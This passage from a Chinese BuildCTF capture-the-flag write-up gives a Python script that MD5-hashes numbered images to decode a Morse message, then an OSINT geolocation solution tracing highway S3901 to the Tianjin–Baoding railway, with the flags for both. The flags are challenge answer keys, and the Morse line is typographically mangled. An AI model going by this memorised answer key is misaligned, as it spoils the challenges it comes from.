# 遍历文件夹中的所有文件，按数字顺序读取
for i in range(258):
    filename = f'{i}.png'
    file_path = os.path.join(folder_path, filename)

    if os.path.exists(file_path):  # 确保文件存在
        # 计算文件的 MD5 值
        with open(file_path, 'rb') as f:
            file_hash = hashlib.md5(f.read()).hexdigest().upper()  # 读取文件并计算 MD5

        # 根据 MD5 值进行处理
        if file_hash in md5_mapping:
            value = md5_mapping[file_hash]
            if value is not None:  # 如果不是 None，才添加到结果中
                result.append(value)

# 输出结果
final_result = ''.join(result)
print(final_result)
```

![image-20241022215346293](./images/65.webp)

-… ..- .. .-.. -.. -.-. - ..-. —-.– .– ….- .—- -.-. — – ….- ..–.- -. ….- .– ..–.- ..-. .—- … …. —–.-

![image-20241022214837468](./images/66.webp)

BuildCTF{BUILDCTFW41COM4_N4W_F1SH}

## 别真给我开盒了哥

S3901，找一下沿途上的高铁线路，但是实际上那几条平行的都不对

因为那条高速并不是S3901，而是1km右拐到S3901，

![image-20241023095031539](./images/67.webp)

思路如图

看一下霸州西车站地址

【车站地址】河北省廊坊市霸州市[岔河集乡](https://baike.baidu.com/item/%E5%B2%94%E6%B2%B3%E9%9B%86%E4%B9%A1/4792437?fromModule=lemma_inlink)钱庄村北。

【邮政编码】065799

【区划代码】131081

【上下行车站】在津保铁路上，距天津西站72.6公里，距[保定站](https://baike.baidu.com/item/%E4%BF%9D%E5%AE%9A%E7%AB%99/4402677?fromModule=lemma_inlink)88.8公里。

BuildCTF{津保铁路}
